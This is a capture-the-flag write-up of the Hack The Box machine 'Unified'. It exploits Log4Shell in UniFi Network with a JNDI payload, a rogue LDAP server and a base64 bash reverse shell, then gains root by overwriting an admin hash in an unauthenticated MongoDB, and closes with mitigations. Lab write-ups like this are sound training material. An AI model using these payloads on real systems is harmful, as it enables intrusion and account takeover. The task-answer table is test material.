---
title: Unified
tags:
  - Linux
  - Very Easy
  - Starting Point
date: 2026-12-13
techniques: Log4Shell (CVE-2021-44228) · Rogue JNDI/LDAP · MongoDB without auth · Admin hash replacement · Credentials in app panel
---

# Unified — Hack The Box (Starting Point Tier 2)

## Summary
Unified is a Linux machine running UniFi Network 6.4.54, a version vulnerable to **Log4Shell (CVE-2021-44228)**. A JNDI string sent in the login request makes the server load a payload from an attacker-controlled LDAP server, which gives a shell as `unifi`. For privilege escalation, the local MongoDB database has no authentication, so we replace the administrator's password hash, log in to the web panel and read the root SSH credentials stored in the site settings.

**Main weakness:** a logging library that executes what you send it, plus an unauthenticated database and root credentials stored where they should not be.

## Concepts & tools
- Port and service enumeration with `nmap` (via my `htb-scaffolder` script)
- Identifying a vulnerable version from the web interface (UniFi 6.4.54)
- Log4Shell / JNDI injection (CVE-2021-44228)
- Intercepting and modifying requests with Burp Suite Repeater
- Confirming out-of-band callbacks with `tcpdump`
- Rogue LDAP server with `rogue-jndi`
- Base64-encoded bash reverse shell and `nc` listener
- Shell upgrade with `script /dev/null -c bash`
- Local process enumeration (`ps aux`) to find services on localhost
- MongoDB shell: reading and updating documents
- Generating a SHA-512 crypt hash with `mkpasswd`

## 1. Enumeration

### Nmap
```bash
nmap -sT -Pn -sCV <TARGET_IP>
```

| Port | Service |
|------|---------|
| 22 | SSH |
| 6789 | `ibm-db2-admin?` (nmap is not sure) |
| 8080 | HTTP (Tomcat), redirects to 8443 `/manage` |
| 8443 | HTTPS — nmap labels it `nagios-nsca`, but the `http-title` and the certificate say **UniFi Network** |
| 8843, 8880 | HTTP (Apache Tomcat) |

![Nmap scan results](images/01-nmap.png)

Lesson here: the service name guessed by nmap can be wrong. The page title and the TLS certificate told the real story.

### Web on 8443
The login page of UniFi Network shows the version: **6.4.54**. Searching that version leads to Log4Shell (CVE-2021-44228). UniFi uses Log4j, and vulnerable versions of Log4j interpret `${jndi:...}` strings inside logged data and fetch objects from remote servers.

## 2. Foothold / Exploitation

### Confirming the vulnerability
I captured the login request (`POST /api/login`) in Burp and sent it to Repeater.

![Login request captured in Burp](images/02-burp-login-request.png)

The `remember` field is logged by the server, so I put the JNDI string there:

```json
"remember": "${jndi:ldap://<TUN0_IP>/test}"
```

![JNDI test string in the remember field](images/03-burp-jndi-test.png)

On my machine I listened for LDAP traffic (port 389):

```bash
sudo tcpdump -i tun0 port 389
```

![tcpdump shows the target connecting to port 389](images/04-tcpdump-ldap-callback.png)

The target connected back to me. That proves the server processes the JNDI lookup, so it is vulnerable.

### Rogue LDAP server and reverse shell
`rogue-jndi` starts a fake LDAP server (port 1389) that answers the lookup with a Java object that runs a command. The command is a bash reverse shell encoded in base64, so special characters (`>`, `&`, spaces) do not break when they are passed through Java.

```bash
echo 'bash -c bash -i >&/dev/tcp/<TUN0_IP>/4444 0>&1' | base64
java -jar target/RogueJndi-1.1.jar --command "bash -c {echo,<BASE64>}|{base64,-d}|{bash,-i}" --hostname "<TUN0_IP>"
nc -lvnp 4444
```

![Payload encoded and rogue-jndi running](images/05-rogue-jndi.png)

Then in Burp the `remember` field points to the `o=tomcat` path of the rogue server:

```json
"remember": "${jndi:ldap://<TUN0_IP>:1389/o=tomcat}"
```

The listener received a shell as `unifi`.

![Reverse shell received](images/06-nc-shell.png)

### Upgrading the shell
The raw shell has no prompt and `Ctrl+C` kills it. This gives a proper pseudo-terminal:

```bash
script /dev/null -c bash
```

### User flag
```
/home/michael/user.txt  ->  <REDACTED>
```

## 3. Privilege Escalation

### Local MongoDB without authentication
Listing processes showed MongoDB running only on localhost:

```bash
ps aux | grep mongo
# ... --bind_ip 127.0.0.1 --port 27117 ...
```

![Shell upgrade, user flag (redacted) and MongoDB process](images/07-shell-upgrade-mongo-process.png)

UniFi stores its data in the `ace` database. MongoDB had no authentication, so as `unifi` I could read the `admin` collection:

```bash
mongo --port 27117 ace --eval "db.admin.find().forEach(printjson);"
```

![Administrator document in MongoDB (hash redacted)](images/08-mongo-admin-find.png)

The `administrator` user has its password hash in the `x_shadow` field (`<REDACTED>`).

### Replacing the admin hash
Cracking the hash is not needed: with write access I can replace it with a hash of a password I know. UniFi uses SHA-512 crypt (`$6$...`):

```bash
mkpasswd -m sha-512 <MY_PASSWORD>
```

```bash
mongo --port 27117 ace --eval 'db.admin.update({"_id": ObjectId("<ADMIN_ID>")}, {$set:{"x_shadow":"<NEW_HASH>"}})'
```

![Admin hash replaced (hash redacted)](images/09-mongo-update-hash.png)

### From the web panel to root
I logged in to the UniFi panel as `administrator` with my new password. In **Settings > Site > Device Authentication** the panel shows the SSH username and password used for devices, and it was `root` with its password (`<REDACTED>`).

![Logged in to UniFi as administrator](images/10-unifi-dashboard.png)

```bash
ssh root@<TARGET_IP>
```

![SSH as root](images/11-root-ssh.png)

```
/root/root.txt  ->  <REDACTED>
```

## HTB task answers
| Task | Answer |
|------|--------|
| CVE of the vulnerability | `CVE-2021-44228` |
| MongoDB function to update users | `db.admin.update()` |
| [TODO: add the other tasks and answers] | |

## Lessons learned
- My first machine of this kind. I felt like a beginner, but step by step it was easier than I expected.
- What got me stuck: encoding the payload in base64 and replacing the admin hash in MongoDB.
- First time deploying a fake LDAP server, and first time upgrading a shell with `script /dev/null -c bash` so commands and `Ctrl+C` work properly.
- Log4Shell works because the logger does not only store text, it *interprets* it: user input reaches a feature that loads remote code.
- Database write access is as good as admin access: you do not need to crack a hash if you can replace it.

## Mitigations
- Update UniFi Network and Log4j to patched versions (Log4j 2.17+), or at least disable JNDI lookups.
- Block outbound LDAP/RMI connections from servers that do not need them.
- Enable authentication on MongoDB, even if it only listens on localhost.
- Do not store reusable root credentials in an application panel; use SSH keys and disable root login over SSH.
